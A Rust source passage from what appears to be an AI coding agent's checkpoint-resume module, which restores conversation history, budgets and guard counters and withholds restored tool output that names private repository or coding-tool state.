use anyhow::{Context, Result};
use colored::*;
use std::time::Instant;
use tracing::{debug, info, warn};

use super::*;
use crate::checkpoint::{capture_git_state, CheckpointManager, TaskCheckpoint, TaskStatus};
#[cfg(feature = "resilience")]
use crate::self_healing::ErrorOccurrence;

/// Why resuming this checkpoint under `config` mixes two backends, or `None`
/// when the endpoint and model match (or the checkpoint predates recording
/// them). History and cumulative cost carry over across a resume, so a
/// silent switch would attribute one model's work and pricing to another.
pub(crate) fn backend_mismatch_warning(
    checkpoint: &crate::session::checkpoint::TaskCheckpoint,
    config: &Config,
) -> Option<String> {
    let mut diffs = Vec::new();
    if let Some(saved) = &checkpoint.run_endpoint {
        let now = crate::session::checkpoint::endpoint_identity(&config.endpoint);
        if *saved != now {
            diffs.push(format!("endpoint {saved} -> {now}"));
        }
    }
    if let Some(saved) = &checkpoint.run_model {
        if *saved != config.model {
            diffs.push(format!("model {saved} -> {}", config.model));
        }
    }
    (!diffs.is_empty()).then(|| {
        format!(
            "this task was started on a different backend ({}); its history and \
             cumulative cost carry over into this run",
            diffs.join(", ")
        )
    })
}

const RESTORED_PRIVATE_STATE_WITHHELD: &str =
    "[trust-gate: restored repository output withheld because it referenced private repository state that broad scans no longer read]";
const RESTORED_PRIVATE_CONTEXT_WITHHELD: &str =
    "[trust-gate: restored context file withheld because automatic context loading no longer reads private coding-tool state]";

/// Prose mentions are not paths. A bare token such as `.git`, or a sentence
/// such as "the .git directory", does not identify private discovery state,
/// and neither do ordinary names such as `.gitignore` or `.claude-example.md`.
/// Restored output is private only when a structured path field (`path`,
/// `file`, `file_path`, `filename`, `root`, `directory`) names a private
/// discovery component, or a tree/grep location prefix is itself a path: a
/// token containing `/` or `\` with a private component, for example
/// `.claude/projects/x` or `src/.git/config`. Source lines, match text, and
/// other prose bodies are not scanned.
fn references_private_discovery_state_path(text: &str) -> bool {
    let body = tool_result_body(text).trim();
    match serde_json::from_str::<serde_json::Value>(body) {
        Ok(serde_json::Value::String(text)) => location_prefix_names_private_discovery(&text),
        Ok(value) => json_has_private_discovery_path(&value),
        Err(_) => location_prefix_names_private_discovery(body),
    }
}

fn tool_result_body(text: &str) -> &str {
    let text = text.trim();
    let Some(body) = text
        .strip_prefix("<tool_result>")
        .and_then(|body| body.strip_suffix("</tool_result>"))
    else {
        return text;
    };
    body.strip_prefix("<error>")
        .and_then(|inner| inner.strip_suffix("</error>"))
        .unwrap_or(body)
}

fn component_is_private_discovery(component: &str) -> bool {
    crate::safety::source_context::is_private_discovery_dir_name(std::ffi::OsStr::new(component))
}

/// `text` is a path or a path argument, not a tool body. A component equal
/// to a private discovery directory matches; `.claude-example.md` does not.
fn path_text_has_private_discovery_component(text: &str) -> bool {
    text.split(|character: char| {
        !(character.is_alphanumeric() || matches!(character, '_' | '-' | '.' | '/' | '\\' | '~'))
    })
    .filter(|token| !token.is_empty())
    .any(|token| token.split(['/', '\\']).any(component_is_private_discovery))
}

fn path_value_names_private_discovery(path: &str) -> bool {
    path.split(['/', '\\'])
        .any(|component| component_is_private_discovery(component.trim()))
}

fn location_prefix_names_private_discovery(text: &str) -> bool {
    text.split(|character: char| {
        !(character.is_alphanumeric() || matches!(character, '_' | '-' | '.' | '/' | '\\' | '~'))
    })
    .filter(|token| !token.is_empty() && (token.contains('/') || token.contains('\\')))
    .any(path_value_names_private_discovery)
}

const RESULT_PATH_KEYS: &[&str] = &["path", "file", "file_path", "filename", "root", "directory"];

fn json_has_private_discovery_path(value: &serde_json::Value) -> bool {
    match value {
        serde_json::Value::Array(items) => items.iter().any(json_has_private_discovery_path),
        serde_json::Value::Object(fields) => fields.iter().any(|(key, child)| {
            if RESULT_PATH_KEYS.contains(&key.as_str()) {
                path_field_names_private_discovery(child)
            } else {
                json_has_private_discovery_path(child)
            }
        }),
        _ => false,
    }
}

fn path_field_names_private_discovery(value: &serde_json::Value) -> bool {
    match value {
        serde_json::Value::String(path) => path_value_names_private_discovery(path),
        serde_json::Value::Array(items) => items.iter().any(path_field_names_private_discovery),
        serde_json::Value::Object(_) => json_has_private_discovery_path(value),
        _ => false,
    }
}

fn generated_context_references_private_state(message: &Message, text: &str) -> bool {
    let internally_named = message
        .name
        .as_deref()
        .is_some_and(|name| name.starts_with("selfware_ctx_"));
    let legacy_header = text
        .starts_with("\n// ═══════════════════════════════════════════\n// FILE: ")
        && text.contains("\n// ═══════════════════════════════════════════\n");
    if !internally_named && !legacy_header {
        return false;
    }

    // Inspect the generated header's path, not the file body: a public source
    // such as the policy implementation itself legitimately contains strings
    // like `.claude` and must survive a resume. New headers JSON-quote the
    // label; old checkpoints stored it verbatim.
    if let Some(label) = text.lines().find_map(|line| line.strip_prefix("// FILE: ")) {
        let decoded = serde_json::from_str::<String>(label).unwrap_or_else(|_| label.to_string());
        return path_text_has_private_discovery_component(&decoded);
    }

    // An internally named generated message without its required header is
    // malformed. If its remaining body names private state, fail closed.
    internally_named && path_text_has_private_discovery_component(text)
}

/// Repository-derived tools that could have persisted private paths or source
/// before the shared walker policy excluded coding-tool state.
///
/// `grep_search` is broad only when its selected path is not an existing,
/// regular, non-symlink file in this agent's workspace. Live grep deliberately
/// preserves explicit-file reads (including files under otherwise private
/// discovery roots), so checkpoint replay must preserve the same boundary.
/// Missing, malformed, directory, and symlink targets remain broad/fail-closed.
fn is_repository_wide_reader(
    tool_name: &str,
    arguments: &str,
    workspace_root: &crate::tools::workspace_root::WorkspaceRoot,
) -> bool {
    if tool_name == "grep_search" {
        let Some(path) = serde_json::from_str::<serde_json::Value>(arguments)
            .ok()
            .and_then(|arguments| {
                arguments
                    .get("path")
                    .and_then(serde_json::Value::as_str)
                    .map(|path| workspace_root.resolve(std::path::Path::new(path)))
            })
        else {
            return true;
        };
        return !matches!(std::fs::symlink_metadata(path), Ok(m) if m.file_type().is_file());
    }

    tool_name.starts_with("lsp_")
        || matches!(
            tool_name,
            "directory_tree"
                | "glob_find"
                | "symbol_search"
                | "search"
                | "context_bulk_read"
                | "context_load_skeleton"
                | "code_introspect"
                | "code_query"
                | "code_plan"
                | "analyze"
                | "tech_debt_report"
                | "code_map"
                | "code_metrics"
                | "localize_issue"
                | "graph_summary"
                | "hotspots"
                | "context_pack"
                | "impact"
                | "neighbors"
                | "test_map"
                | "cycles"
                | "dups"
        )
}

fn value_selects_private_discovery_state(value: &serde_json::Value) -> bool {
    match value {
        serde_json::Value::String(value) => path_text_has_private_discovery_component(value),
        serde_json::Value::Array(values) => {
            values.iter().any(value_selects_private_discovery_state)
        }
        _ => false,
    }
}

/// Detect a persisted repository-wide call whose selected root is private
/// under today's discovery policy. The result must be withheld even when its
/// entries are relative and do not repeat the private root in their payload.
fn arguments_select_private_discovery_state(tool_name: &str, arguments: &str) -> bool {
    let Ok(arguments) = serde_json::from_str::<serde_json::Value>(arguments) else {
        return false;
    };
    const PATH_KEYS: &[&str] = &[
        "path",
        "file_path",
        "file",
        "filename",
        "target",
        "root",
        "root_path",
        "repo_path",
        "project_root",
        "workspace_root",
        "workspace",
        "scope",
        "codebase_root",
        "directory",
        "dir",
        "focus",
        "paths",
        "files",
        "node",
        "node_id",
    ];
    if PATH_KEYS.iter().any(|key| {
        arguments
            .get(*key)
            .is_some_and(value_selects_private_discovery_state)
    }) {
        return true;
    }
    matches!(tool_name, "glob_find" | "context_bulk_read")
        && arguments
            .get("pattern")
            .is_some_and(value_selects_private_discovery_state)
}

fn replace_restored_message_content(message: &mut Message, replacement: &str, xml: bool) {
    message.content = if xml {
        format!("<tool_result>{replacement}</tool_result>").into()
    } else {
        replacement.to_string().into()
    };
}

impl Agent {
    /// Reconstruct any missing `<tool_result>` / `role="tool"` message when a
    /// checkpoint's `messages` ends on an `assistant` tool-call message whose
    /// execution was already recorded in `logs` (or interrupted before result
    /// persistence). Prevents a resumed session from sending a dangling
    /// assistant tool call without its result on the next turn.
    pub(super) fn repair_dangling_assistant_tool_calls(
        messages: &mut Vec<Message>,
        logs: &[crate::checkpoint::ToolCallLog],
    ) {
        fn json_args_match(a: &str, b: &str) -> bool {
            let a = a.trim();
            let b = b.trim();
            a == b
                || serde_json::from_str::<serde_json::Value>(a)
                    .ok()
                    .zip(serde_json::from_str::<serde_json::Value>(b).ok())
                    .is_some_and(|(va, vb)| va == vb)
        }

        fn count_matching_calls_in_messages(
            messages: &[Message],
            tool_name: &str,
            arguments: &str,
        ) -> usize {
            let mut count = 0usize;
            for msg in messages {
                if msg.role != "assistant" {
                    continue;
                }
                if let Some(calls) = &msg.tool_calls {
                    if !calls.is_empty() {
                        count += calls
                            .iter()
                            .filter(|c| {
                                c.function.name == tool_name
                                    && json_args_match(&c.function.arguments, arguments)
                            })
                            .count();
                        continue;
                    }
                }
                let parsed =
                    crate::tool_parser::parse_tool_calls(&msg.content.text_all()).tool_calls;
                count += parsed
                    .iter()
                    .filter(|c| {
                        c.tool_name == tool_name
                            && json_args_match(&c.arguments.to_string(), arguments)
                    })
                    .count();
            }
            count
        }

        fn count_matching_logs(
            logs: &[crate::checkpoint::ToolCallLog],
            tool_name: &str,
            arguments: &str,
        ) -> usize {
            logs.iter()
                .filter(|log| {
                    log.tool_name == tool_name && json_args_match(&log.arguments, arguments)
                })
                .count()
        }

        // Pass 1: Repair any assistant turn with native `tool_calls` across
        // the entire conversation whose immediately following contiguous
        // `role == "tool"` run is missing one or more call IDs. Splicing at
        // `run_end` places synthetic tool results strictly BEFORE any
        // subsequent `user` message (e.g. `"[Task interrupted by user]"`).
        let mut idx = 0usize;
        while idx < messages.len() {
            let calls = if messages[idx].role == "assistant" {
                messages[idx]
                    .tool_calls
                    .as_ref()
                    .filter(|c| !c.is_empty())
                    .cloned()
            } else {
                None
            };
            let Some(calls) = calls else {
                idx += 1;
                continue;
            };

            let mut run_end = idx + 1;
            while run_end < messages.len() && messages[run_end].role == "tool" {
                run_end += 1;
            }

            let present_ids: std::collections::HashSet<String> = messages[idx + 1..run_end]
                .iter()
                .filter_map(|m| m.tool_call_id.clone())
                .collect();
            let missing: Vec<(usize, _)> = calls
                .iter()
                .enumerate()
                .filter(|(_, c)| !present_ids.contains(&c.id))
                .map(|(call_idx, c)| (call_idx, c.clone()))
                .collect();

            if missing.is_empty() {
                idx = run_end;
                continue;
            }

            let is_last_native_tool_turn = !messages[run_end..].iter().any(|m| {
                m.role == "assistant" && m.tool_calls.as_ref().is_some_and(|c| !c.is_empty())
            });
            let tail_matches = is_last_native_tool_turn
                && logs.len() >= calls.len()
                && logs[logs.len() - calls.len()..]
                    .iter()
                    .zip(calls.iter())
                    .all(|(log, call)| {
                        log.tool_name == call.function.name
                            && json_args_match(&log.arguments, &call.function.arguments)
                            && count_matching_logs(
                                logs,
                                &call.function.name,
                                &call.function.arguments,
                            ) >= count_matching_calls_in_messages(
                                messages,
                                &call.function.name,
                                &call.function.arguments,
                            )
                    });

            let mut to_insert = Vec::with_capacity(missing.len());
            if tail_matches {
                let log_slice = &logs[logs.len() - calls.len()..];
                for (call_idx, call) in missing {
                    let log = &log_slice[call_idx];
                    let raw = log.result.as_deref().unwrap_or(if log.success {
                        r#"{"status":"ok"}"#
                    } else {
                        r#"{"error":"Tool call failed"}"#
                    });
                    to_insert.push(Message::tool(raw, &call.id));
                }
            } else {
                for (_, call) in missing {
                    let payload = serde_json::json!({
                        "error": format!(
                            "Tool '{}' was interrupted before completion; re-run if needed.",
                            call.function.name
                        )
                    })
                    .to_string();
                    to_insert.push(Message::tool(payload, &call.id));
                }
            }
            let inserted = to_insert.len();
            messages.splice(run_end..run_end, to_insert);
            idx = run_end + inserted;
        }

        // Pass 2: Legacy XML tool-call tail repair when the conversation ends
        // on an assistant message carrying XML tool calls without native IDs.
        let Some(last) = messages.last() else {
            return;
        };
        if last.role != "assistant" || last.tool_calls.as_ref().is_some_and(|c| !c.is_empty()) {
            return;
        }
        let parsed = crate::tool_parser::parse_tool_calls(&last.content.text_all()).tool_calls;
        if parsed.is_empty() {
            return;
        }
        let tail_matches = logs.len() >= parsed.len()
            && logs[logs.len() - parsed.len()..]
                .iter()
                .zip(parsed.iter())
                .all(|(log, call)| {
                    let call_args = call.arguments.to_string();
                    log.tool_name == call.tool_name
                        && json_args_match(&log.arguments, &call_args)
                        && count_matching_logs(logs, &call.tool_name, &call_args)
                            >= count_matching_calls_in_messages(
                                messages,
                                &call.tool_name,
                                &call_args,
                            )
                });
        if tail_matches {
            for log in &logs[logs.len() - parsed.len()..] {
                let raw = log.result.as_deref().unwrap_or(if log.success {
                    r#"{"status":"ok"}"#
                } else {
                    "Tool call failed"
                });
                let wrapped = super::result_envelope::wrap(raw, log.success);
                messages.push(Message::user(wrapped));
            }
        } else {
            for call in &parsed {
                let wrapped = super::result_envelope::wrap(
                    &format!(
                        "Tool '{}' was interrupted before completion; re-run if needed.",
                        call.tool_name
                    ),
                    false,
                );
                messages.push(Message::user(wrapped));
            }
        }
    }

    /// Re-apply today's source policy to persisted tool data. User-authored
    /// instructions are not a sanitization target: legacy XML results require
    /// an adjacent assistant call or an exact execution-log match as provenance.
    pub(super) fn sanitize_restored_tool_messages(
        &mut self,
        messages: &mut [Message],
        logs: &[crate::checkpoint::ToolCallLog],
    ) {
        use crate::api::types::{ContentBlock, MessageContent};
        let mut native_calls = std::collections::HashMap::<String, (String, String)>::new();
        let mut pending_xml = std::collections::VecDeque::<(String, String)>::new();
        for message in messages {
            if message.role == "assistant" {
                pending_xml.clear();
                if let Some(calls) = &message.tool_calls {
                    for call in calls {
                        native_calls.insert(
                            call.id.clone(),
                            (call.function.name.clone(), call.function.arguments.clone()),
                        );
                    }
                }
                if message.tool_calls.as_ref().is_none_or(Vec::is_empty) {
                    for call in
                        crate::tool_parser::parse_tool_calls(&message.content.text_all()).tool_calls
                    {
                        pending_xml.push_back((call.tool_name, call.arguments.to_string()));
                    }
                }
                continue;
            }
            let text = message.content.text_all();
            let xml_body = text
                .strip_prefix("<tool_result>")
                .and_then(|body| body.strip_suffix("</tool_result>"));
            // `/ctx load` historically stored generated file bodies as user
            // messages. They have no adjacent tool call to recover provenance
            // from, so withhold only the internally identifiable message whose
            // body names private state; ordinary user text remains untouched.
            if generated_context_references_private_state(message, &text) {
                replace_restored_message_content(message, RESTORED_PRIVATE_CONTEXT_WITHHELD, false);
                self.trust_gate_findings = self.trust_gate_findings.saturating_add(1);
                warn!(
                    message_name = ?message.name,
                    "Withheld restored automatic context from private coding-tool state"
                );
                pending_xml.clear();
                continue;
            }
            let provenance = if message.role == "tool" {
                Some(
                    message
                        .tool_call_id
                        .as_ref()
                        .and_then(|id| native_calls.get(id))
                        .cloned()
                        .or_else(|| {
                            logs.iter()
                                .rev()
                                .find(|log| log.result.as_deref() == Some(text.as_str()))
                                .map(|log| (log.tool_name.clone(), log.arguments.clone()))
                        })
                        .unwrap_or_else(|| ("restored_tool".to_string(), "{}".to_string())),
                )
            } else if message.role == "user" && (xml_body.is_some() || message.content.has_images())
            {
                pending_xml.pop_front().or_else(|| {
                    let body = xml_body?;
                    let body = body
                        .strip_prefix("<error>")
                        .and_then(|b| b.strip_suffix("</error>"))
                        .unwrap_or(body);
                    logs.iter()
                        .rev()
                        .find(|log| log.result.as_deref() == Some(body))
                        .map(|log| (log.tool_name.clone(), log.arguments.clone()))
                })
            } else {
                pending_xml.clear();
                None
            };
            let Some((tool_name, arguments)) = provenance else {
                continue;
            };
            // A legacy repository result can pass today's path check via its
            // old allowed root while a structured path in the payload still
            // names state broad discovery excludes. Explicit private roots
            // are also withheld: replay must enforce the current policy,
            // including relative result entries that omit their private root.
            // Prose mentions are not paths.
            let references_private_state = references_private_discovery_state_path(&text);
            if (tool_name == "restored_tool" && references_private_state)
                || (is_repository_wide_reader(&tool_name, &arguments, self.tools.workspace_root())
                    && (references_private_state
                        || arguments_select_private_discovery_state(&tool_name, &arguments)))
            {
                replace_restored_message_content(
                    message,
                    RESTORED_PRIVATE_STATE_WITHHELD,
                    xml_body.is_some(),
                );
                self.trust_gate_findings = self.trust_gate_findings.saturating_add(1);
                warn!(
                    tool = %tool_name,
                    "Withheld restored broad repository output that referenced private repository state"
                );
                continue;
            }
            // A remote/MCP tool's `path` may be an API resource identifier,
            // not a host filesystem source. Only known local readers/writers
            // inherit the workspace path policy.
            let local_paths = tool_name.starts_with("file_")
                || tool_name.starts_with("context_")
                || tool_name.starts_with("git_")
                || tool_name.starts_with("lsp_")
                || matches!(
                    tool_name.as_str(),
                    "directory_tree"
                        | "patch_apply"
                        | "symbol_search"
                        | "search"
                        | "grep_search"
                        | "glob_find"
                        | "analyze"
                        | "tech_debt_report"
                        | "code_introspect"
                        | "code_query"
                        | "code_plan"
                        | "localize_issue"
                        | "code_map"
                        | "code_metrics"
                        | "graph_summary"
                        | "hotspots"
                        | "impact"
                        | "neighbors"
                        | "test_map"
                        | "cycles"
                        | "dups"
                        | "vision_analyze"
                        | "vision_compare"
                );
            let paths_allowed = !local_paths
                || serde_json::from_str::<serde_json::Value>(&arguments)
                    .ok()
                    .is_none_or(|args| {
                        let mut paths: Vec<&str> = [
                            "path",
                            "file_path",
                            "file",
                            "filename",
                            "target",
                            "repo_path",
                            "scope",
                            "codebase_root",
                            "root",
                            "directory",
                            "dir",
                            "image_path",
                            "image_a",
                            "image_b",
                        ]
                        .iter()
                        .filter_map(|key| args.get(*key).and_then(|v| v.as_str()))
                        .collect();
                        // Include legacy bulk-loader arrays and multi-file tool schemas.
                        for key in ["paths", "files"] {
                            if let Some(values) = args.get(key).and_then(|v| v.as_array()) {
                                paths.extend(values.iter().filter_map(|v| v.as_str()));
                            }
                        }
                        if let Some(edits) = args.get("edits").and_then(|v| v.as_array()) {
                            paths.extend(
                                edits
                                    .iter()
                                    .filter_map(|edit| edit.get("path").and_then(|v| v.as_str())),
                            );
                        }
                        // patch_apply names its targets only in the diff
                        // headers (N1 Rule-5 sweep).
                        let patch_targets = if tool_name == "patch_apply" {
                            super::tool_dispatch::written_paths_for_tool_call(&tool_name, &args)
                        } else {
                            Vec::new()
                        };
                        paths.into_iter().all(|path| {
                            self.validate_context_path(std::path::Path::new(path))
                                .is_ok()
                        }) && patch_targets
                            .iter()
                            .all(|path| self.validate_context_path(path).is_ok())
                    });
            if !paths_allowed {
                let removed = "[trust-gate: restored tool output withheld because its source path is no longer allowed]";
                self.trust_gate_findings += 1;
                message.content = if xml_body.is_some() {
                    format!("<tool_result>{removed}</tool_result>").into()
                } else {
                    removed.into()
                };
                continue;
            }
            let xml_error = xml_body.and_then(|body| {
                body.strip_prefix("<error>")
                    .and_then(|b| b.strip_suffix("</error>"))
            });
            let source_text = xml_error.or(xml_body).unwrap_or(&text);
            let gate = super::tool_dispatch::sanitize_tool_context(
                &tool_name,
                &arguments,
                source_text,
                self.config.safety.trust_gate_tool_results,
            );
            self.trust_gate_findings += gate.sanitized;
            if gate.content == source_text {
                continue;
            }
            let content_to_store = if xml_error.is_some() {
                format!("<tool_result><error>{}</error></tool_result>", gate.content)
            } else if xml_body.is_some() {
                format!("<tool_result>{}</tool_result>", gate.content)
            } else {
                gate.content
            };
            match &mut message.content {
                MessageContent::Text(content) => *content = content_to_store,
                MessageContent::Blocks(blocks) => {
                    // Scan all text together (credentials can span blocks), and
                    // retain allowed images rather than flattening multimodal data.
                    let mut replacement = Some(content_to_store);
                    blocks.retain_mut(|block| match block {
                        ContentBlock::Text { text } => {
                            if let Some(content) = replacement.take() {
                                *text = content;
                                true
                            } else {
                                false
                            }
                        }
                        _ => true,
                    });
                }
            }
        }
    }

    /// Resume a task from a checkpoint
    pub async fn resume(config: Config, task_id: &str) -> Result<Self> {
        Self::resume_boxed(config, task_id).await
    }

    #[inline(never)]
    fn resume_boxed(
        config: Config,
        task_id: &str,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Result<Self>> + Send + '_>> {
        Box::pin(Self::resume_inner(config, task_id))
    }

    async fn resume_inner(mut config: Config, task_id: &str) -> Result<Self> {
        // Wrap the sync CheckpointManager::default_path() in spawn_blocking to
        // avoid stalling the async runtime with blocking fs I/O.
        let checkpoint_manager = tokio::task::spawn_blocking(CheckpointManager::default_path)
            .await
            .context("Checkpoint manager init task panicked")?
            .context("Failed to initialize checkpoint manager")?;

        let checkpoint = checkpoint_manager
            .load(task_id)
            .with_context(|| format!("Failed to load checkpoint for task: {}", task_id))?;

        // Validate checkpoint integrity before attempting restore.
        // This prevents leaving the agent in a half-restored state if the
        // checkpoint data is inconsistent.
        if checkpoint.current_step > 0 && checkpoint.messages.is_empty() {
            anyhow::bail!(
                "Corrupt checkpoint: step {} but no messages (task: {})",
                checkpoint.current_step,
                task_id
            );
        }

        // Human chrome. Structured output (`--output-format json` /
        // `stream-json`) keeps stdout for the result object alone, so the
        // chrome goes to stderr there (D8 follow-up: these lines preceded the
        // resumed run's JSON result on stdout).
        let chrome = |line: String| crate::output::chrome_line(&line);
        chrome(format!(
            "{} Resuming task: {}",
            "🔄".bright_cyan(),
            checkpoint.task_description.bright_white()
        ));
        chrome(format!(
            "   Current step: {}, Status: {:?}",
            checkpoint.current_step, checkpoint.status
        ));
        if let Some(warning) = backend_mismatch_warning(&checkpoint, &config) {
            chrome(format!("   {} {}", "⚠️".bright_yellow(), warning));
        }

        // Restore the hard budget caps persisted at checkpoint time, unless the
        // resume command re-passed a flag (CLI override wins). Without this a
        // resume that omits the flags would run uncapped even though cumulative
        // consumption is restored — the "uncapped resume = unbounded spend" gap.
        restore_budget_caps_from_checkpoint(&mut config, &checkpoint);
        if checkpoint.max_budget_tokens.is_some()
            || checkpoint.max_wall_secs.is_some()
            || checkpoint.max_cost_usd.is_some()
        {
            chrome(format!(
                "   Budget caps: tokens={:?}, wall_secs={:?}, cost_usd={:?}",
                config.agent.max_budget_tokens,
                config.agent.max_wall_secs,
                config.agent.max_cost_usd
            ));
        }

        // Build all restored state in temporary variables first, then commit
        // atomically to the agent. This prevents partial state if any step fails.
        let mut restored_messages = checkpoint.messages.clone();
        let mut restored_loop = AgentLoop::new(config.agent.max_iterations);

        // Restore the adaptive budget earned before the checkpoint: the
        // extended cap and the grants already consumed. Without this a resume
        // silently dropped earned extensions — the run restarted at the
        // configured cap, and with the extension ceiling unspent it re-earned
        // grants it had already used (2026-09-22 long-horizon finding). Done
        // BEFORE the step/iteration restore below so even the legacy replay
        // path evaluates the cap trips against the extended budget.
        if let Some(persisted_cap) = checkpoint.effective_max_iterations {
            restored_loop.restore_budget_extension(persisted_cap, checkpoint.extensions_granted);
        }

        // Restore exact loop progress when available.
        // Older checkpoints may not have an iteration value, so keep fallback logic.
        //
        // Resume fairness: a task checkpointed near its iteration cap would
        // immediately fail with "max iterations" on resume. Instead of
        // restoring the old iteration counter verbatim, we reset it to 0 so
        // the resumed task gets a full budget of additional iterations. The
        // step counter is still restored so the agent knows where it left off.
        // (The wall-clock baseline is reset separately in continue_execution.)
        if checkpoint.current_iteration > 0 {
            restored_loop.restore_progress(checkpoint.current_step, 0);
        } else {
            // Backward-compatible restore for legacy checkpoints.
            for _ in 0..checkpoint.current_step {
                restored_loop.next_state(); // consumes one iteration
                restored_loop
                    .increment_step()
                    .map_err(anyhow::Error::from)?;
            }
            restored_loop
                .transition_to(AgentState::Executing {
                    step: checkpoint.current_step,
                })
                .map_err(anyhow::Error::from)?;
        }
        // The per-segment iteration counter reset above is budget fairness;
        // the chain-wide total must still accumulate across every segment of
        // the task so the end-of-run summary (and the next checkpoint) report
        // the whole chain rather than the final segment alone.
        restored_loop.set_prior_iterations(checkpoint.cumulative_iterations);
        // The auto-continue chain bound is per-TASK, not per-process: a task
        // resumed after chaining continuations keeps counting against
        // `MAX_AUTO_CONTINUES` instead of receiving a fresh budget of 3
        // chains on every restart. Legacy checkpoints predate the field and
        // deserialize it as 0, which grants a fresh budget — acceptable for
        // old data, never for new checkpoints.
        restored_loop.set_auto_continue_count(checkpoint.auto_continue_count);
        // `num_turns` / the summary's `turns` are whole-task counts like
        // `cumulative_iterations`: without this a resumed run reported only
        // the final segment's turns next to chain-wide iterations and cost.
        restored_loop.set_prior_turns(checkpoint.cumulative_turns);

        let checkpoint_tool_calls = checkpoint.tool_calls.len();

        // Create the agent and commit all restored state at once
        let mut agent = Self::new(config).await?;
        while restored_messages.len() > 2 {
            let should_strip = restored_messages.last().is_some_and(|m| {
                let text = m.content.text();
                let trimmed = text.trim();
                (m.role == "user" || m.role == "system")
                    && (trimmed == "[Task interrupted by user]"
                        || trimmed.starts_with("[CAREFUL MODE]")
                        || trimmed
                            .starts_with("<selfware_system_directive>\nResumed from a checkpoint."))
            });
            if should_strip {
                restored_messages.pop();
            } else {
                break;
            }
        }
        Self::repair_dangling_assistant_tool_calls(&mut restored_messages, &checkpoint.tool_calls);
        agent.sanitize_restored_tool_messages(&mut restored_messages, &checkpoint.tool_calls);
        let mut checkpoint = checkpoint;
        if checkpoint.messages.len() != restored_messages.len() {
            checkpoint.set_messages(restored_messages.clone());
        }
        // Monotonically restore persisted capability-dropping session taint
        // (both axes + bounded provenance) before committing `current_checkpoint`
        // and propagate to subagent/supervision handles (`ML-04`).
        agent.session_taint.merge(&checkpoint.session_taint);
        if let Some(inherited) =
            crate::supervision::run_supervisor::current_inherited_subagent_taint()
        {
            agent.session_taint.merge(&inherited);
        }
        checkpoint.session_taint = agent.session_taint.clone();
        agent.messages = restored_messages;
        agent.loop_control = restored_loop;
        agent.current_checkpoint = Some(checkpoint.clone());
        agent.checkpoint_manager = Some(checkpoint_manager);
        agent.propagate_session_taint_handles();
        agent.sync_path_key_root();
        agent.compressor.observe_work(&agent.messages);
        if crate::token_count::estimate_messages_tokens(&agent.messages) > agent.max_context_tokens
            || agent.compressor.over_message_cap(&agent.messages)
        {
            agent.trim_message_history();
            if agent.compressor.over_message_cap(&agent.messages) {
                agent.messages = agent
                    .compressor
                    .hard_compress_with_task(&agent.messages, agent.current_task_text());
            }
            info!(
                "Trimmed oversized restored history on resume ({} msgs, ~{} tokens, budget {})",
                agent.messages.len(),
                agent.estimate_messages_tokens(),
                agent.max_context_tokens
            );
        }
        // Restore the cumulative budget so the wall-clock / token caps continue
        // accumulating across resume instead of restarting from zero.
        // Outstanding obligations survive a restart. A resume that dropped them
        // would forgive every unread change in the session, which is precisely
        // the "waiting clears debt" failure in a different costume.
        agent.evidence_ledger = checkpoint.evidence_ledger.clone();
        agent.prior_elapsed_secs = checkpoint.elapsed_wall_secs;
        // Restore EVERY usage counter, not just the total (N7): with only
        // `.total` restored, `.input`/`.output` restarted at 0 and the resumed
        // result reported a total that exceeded input + output by exactly the
        // earlier segments' usage. Legacy checkpoints carry no split — there
        // only the total is known, so `.input`/`.output` cover the resumed
        // segment alone. Every recompute site therefore still DELTA-ADDS each
        // new step's tokens to `.total` instead of recomputing
        // `total = input + output`, which would erase a legacy restored budget.
        agent.cumulative_token_usage.total = checkpoint.cumulative_tokens;
        if let Some(split) = checkpoint.cumulative_token_split {
            agent.cumulative_token_usage.input = split.input;
            agent.cumulative_token_usage.output = split.output;
            agent.cumulative_token_usage.reasoning = split.reasoning;
        }
        agent.cumulative_cost_usd = checkpoint.cumulative_cost_usd;
        agent
            .client
            .restore_wall_budget(checkpoint.elapsed_wall_secs);
        agent.client.mark_restored_usage();
        agent
            .client
            .ensure_budget_floor(checkpoint.cumulative_tokens, checkpoint.cumulative_cost_usd);
        // Restore anti-thrash guard counters so a crash-looping task can't reset
        // its way out of the guards on every resume.
        agent.consecutive_no_action_prompts =
            checkpoint.guard_counters.consecutive_no_action_prompts;
        agent.mutation_gate_rejections = checkpoint.guard_counters.mutation_gate_rejections;
        agent.prefill_400_count = checkpoint.guard_counters.prefill_400_count;
        // Derived state: the breaker opens at the third prefill 400.
        agent.prefill_breaker_open = agent.prefill_400_count >= 3;
        // Restore the verification ledger so UNVERIFIED pre-checkpoint edits
        // stay unverified across resume — resetting the counters to 0 made
        // `last_successful >= mutation_sequence` trivially true and the
        // completion gate accepted stale work (external review finding).
        agent.mutation_sequence = checkpoint.guard_counters.mutation_sequence;
        agent.last_successful_verification_mutation_sequence = checkpoint
            .guard_counters
            .last_successful_verification_mutation_sequence;
        agent.last_failed_verification_mutation_sequence = checkpoint
            .guard_counters
            .last_failed_verification_mutation_sequence;
        agent.last_failed_verification_summary = checkpoint
            .guard_counters
            .last_failed_verification_summary
            .clone();
        agent.verification_failures = checkpoint.guard_counters.verification_failures.clone();
        let task_root_for_restore = agent.verification_task_root();
        let discharged_false_positive = agent.verification_failures.normalize_restored_at(
            &checkpoint.tool_calls,
            checkpoint
                .guard_counters
                .last_successful_verification_mutation_sequence,
            &task_root_for_restore,
        );
        // The rest of the per-run guard state (review finding: the D9
        // not-run waiver was lost, so a resume on a host without the
        // toolchain was refused with a bogus StaleVerification; Rule-5
        // sweep: the lifetime call counts, the stale-verification and
        // progress guards, careful mode and the citation correction rounds).
        let guards = &checkpoint.guard_counters;
        agent.last_not_run_verification_mutation_sequence =
            guards.last_not_run_verification_mutation_sequence;
        let actual_mutating = checkpoint
            .tool_calls
            .iter()
            .filter(|call| {
                call.success && {
                    let args = serde_json::from_str::<serde_json::Value>(&call.arguments)
                        .unwrap_or(serde_json::Value::Null);
                    super::tool_dispatch::tool_call_is_mutating(&call.tool_name, &args)
                }
            })
            .count();
        agent.mutating_tool_call_count =
            if !checkpoint.tool_calls.is_empty() && actual_mutating == 0 {
                0
            } else {
                guards.mutating_tool_call_count.unwrap_or(actual_mutating)
            };
        if !checkpoint.tool_calls.is_empty() && actual_mutating == 0 {
            agent.mutation_sequence = 0;
        }
        agent.total_tool_call_count = guards
            .total_tool_call_count
            .unwrap_or(checkpoint.tool_calls.len());
        agent.consecutive_stale_verification = guards.consecutive_stale_verification;
        agent.progress_guard_fire_count = guards.progress_guard_fire_count;
        agent.rigor_mode = if agent.mutation_sequence == 0 {
            false
